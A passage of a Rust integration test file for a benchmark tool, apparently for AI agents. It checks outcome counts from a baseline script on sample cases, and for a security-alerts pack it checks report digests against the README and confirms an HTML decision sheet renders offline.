        &mixed_cases,
        concat!(
            "# comment line\n",
            "\n",
            "{\"id\":\"u1\",\"action\":\"Ambiguous alert\",\"expected\":\"on_unknown_outcome\",\"tool_context\":\"unclear snippet\",\"fault\":\"stale_state\"}\n",
            "{\"id\":\"u2\",\"action\":\"Unknown expected label\",\"expected\":\"bogus_label\",\"tool_context\":\"other\"}\n"
        ),
    )
    .unwrap();
    let out_mixed = Command::new("node")
        .arg(&script)
        .env("GEOMETER_CASES_FILE", &mixed_cases)
        .output()
        .expect("run static-baseline on mixed cases");
    assert!(
        out_mixed.status.success(),
        "static-baseline failed on mixed cases: {}",
        String::from_utf8_lossy(&out_mixed.stderr)
    );
    let parsed_mixed: J = serde_json::from_slice(&out_mixed.stdout).unwrap();
    // SEEDS = 2 -> 2 cases * 2 seeds = 4 attempts: 2 confirmed (u1 held for human) + 2 unknown (u2 bogus_label).
    assert_eq!(parsed_mixed["tasks_attempted"], 4);
    assert_eq!(parsed_mixed["confirmed_completions"], 2);
    assert_eq!(parsed_mixed["correct_escalations"], 2);
    assert_eq!(parsed_mixed["unknown_outcomes"], 2);
    assert_eq!(parsed_mixed["unresolved_tasks"], 2);
    assert_eq!(parsed_mixed["exercised_faults"], json!(["stale_state"]));
}

#[test]
fn p2_2_security_alerts_bench_report_digests_and_explain_html_render_match_pack() {
    let pack_dir = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
        .join("../../qualification/benchmarks/security-alerts-v1");
    let charter = geo_charter::load_charter_file(&pack_dir.join("geometer.charter.yaml"))
        .expect("load security-alerts charter");
    let spec = geo_charter::load_bench_spec_file(&pack_dir.join("bench-spec-deepinfra.yaml"))
        .expect("load deepinfra bench spec");
    let cases = geo_charter::load_bench_cases_file("security-alerts", &pack_dir.join("cases.jsonl"))
        .expect("load security-alerts cases.jsonl");

    let expected_dataset_sha = geo_charter::compute_cases_digest(&cases);

    let report = geo_charter::load_bench_report_file(&pack_dir.join("bench-report.json"))
        .expect("load security-alerts bench-report.json");
    // The cases are the ones of the measured run.
    assert_eq!(
        report.dataset_sha256.as_deref(),
        Some(expected_dataset_sha.as_str()),
        "expected dataset_sha256 = {expected_dataset_sha}"
    );
    // The rules and the plan got another title after the run, so their digests differ from the
    // report's. The README names both, and this keeps its table true.
    let expected_spec_sha = report.spec_sha256.clone().expect("spec_sha256 populated");
    let readme = fs::read_to_string(pack_dir.join("README.md")).expect("read README.md");
    for digest in [
        report.charter_digest.clone(),
        expected_spec_sha.clone(),
        expected_dataset_sha.clone(),
        charter.digest(),
        geo_charter::compute_spec_digest(&spec),
    ] {
        assert!(readme.contains(&digest), "README.md must name {digest}");
    }
    let cfg = report
        .execution_config
        .as_ref()
        .expect("execution_config populated");
    assert_eq!(cfg.cli_version, "0.2.5");
    assert_eq!(cfg.seeds, vec![1, 2]);
    assert_eq!(cfg.max_output_tokens, Some(96));
    assert_eq!(cfg.timeout_ms, Some(30_000));
    assert_eq!(cfg.provider_models.len(), 5);

    // Verify `geo explain bench-report.json --out <tmp.html>` renders cleanly offline.
    let tmp = tempfile::tempdir().unwrap();
    let rendered = tmp.path().join("decision-sheet.html");
    let out = Command::new(geo_bin())
        .args([
            "explain",
            pack_dir.join("bench-report.json").to_str().unwrap(),
            "--out",
            rendered.to_str().unwrap(),
        ])
        .output()
        .expect("run geo explain --out");
    assert!(
        out.status.success(),
        "geo explain --out failed: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(stdout.contains(&expected_spec_sha));
    assert!(stdout.contains(&expected_dataset_sha));
    assert!(stdout.contains("max_output_tokens 96"));

    let html = fs::read_to_string(&rendered).unwrap();
    assert!(html.contains(&expected_spec_sha));
    assert!(html.contains(&expected_dataset_sha));
    assert!(!html.contains("explicit safe AppSec patterns"));
    assert!(!html.contains("<script"));
}
